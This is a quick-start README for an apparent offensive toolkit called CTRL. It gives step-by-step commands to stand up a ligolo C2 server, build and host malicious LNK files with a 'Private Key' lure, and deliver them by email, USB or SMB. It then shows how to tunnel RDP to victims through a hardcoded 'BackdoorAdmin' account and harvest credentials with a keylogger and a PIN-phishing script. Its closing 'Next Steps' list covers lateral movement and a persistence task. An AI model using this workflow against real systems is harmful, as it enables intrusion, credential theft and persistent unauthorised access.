# CTRL Toolkit — Quick Start (5 min)

> Get CTRL up and running in 5 minutes.

---

## 🚀 Step 1: Setup C2 (Linux Server)

```bash
cd /home/atf/AtF/Konnekt-FrameWork/1NITIAL_ACCESS/FORMATS_Payloads/LNK/CTRL/c2_server
sudo ./ligolo_server_setup.sh

# Server listens on 0.0.0.0:7000
# Logs: tail -f /tmp/ligolo-server.log
```

---

## 📦 Step 2: Build Payloads

```bash
cd ../demo
./build_all.sh

# Enter when prompted:
#   C2 Host: your.c2server.com
#   C2 Port: 7000
#   HTTP Port: 8080
```

**Output**: `payloads/Private Key #kfxm7p9q_yek.lnk`

---

## 🌐 Step 3: Host Payloads (HTTP)

```bash
cd payloads
python3 -m http.server 8080
```

---

## 📧 Step 4: Deliver LNK

**Methods**: Email (zip), USB, SMB share

**Lures**: "Private Key #kfxm7p9q_yek.lnk" or rename to fit scenario

---

## 🔗 Step 5: Wait for Callback

**Monitor**:
```bash
tail -f /tmp/ligolo-server.log
# Or watch ligolo-proxy console for: [INFO] Agent connected
```

When connected:
```bash
ligolo-ng» session
ligolo-ng» session 1
ligolo-ng» listener_add --addr 0.0.0.0:33890 --to 127.0.0.1:3389
```

---

## 🖥️ Step 6: RDP to Victim

```bash
# Linux
xfreerdp /u:BackdoorAdmin /p:'P@ssw0rd!2026#Secure' /v:YOUR_C2_IP:33890

# Windows
mstsc /v:YOUR_C2_IP:33890
```

**Credentials**:
- User: `BackdoorAdmin`
- Pass: `P@ssw0rd!2026#Secure`

---

## 🔐 Step 7: Harvest Credentials

**Option A: Keylogger**
```cmd
C:\Temp> python ctrl_toolkit\keylogger.py
C:\Temp> Get-Content keylog.txt -Wait
```

**Option B: PIN Phish**
```cmd
C:\Temp> python ctrl_toolkit\credential_phish.py
C:\Temp> type keylog.txt | findstr "PIN CAPTURED"
```

---

## 📚 Next Steps

- **Lateral Movement**: Add routes via ligolo (`ip route add 10.0.2.0/24 dev ligolo`)
- **Persistence Check**: `schtasks /query /tn SystemMaintenanceTask`
- **Cleanup**: See [OPERATORS_GUIDE.md](OPERATORS_GUIDE.md#cleanup)

---

**Full Documentation**: [OPERATORS_GUIDE.md](OPERATORS_GUIDE.md)  
**Technical Analysis**: [ANALYSIS.md](ANALYSIS.md)  
**Detection IOCs**: [DETECTION.md](DETECTION.md)
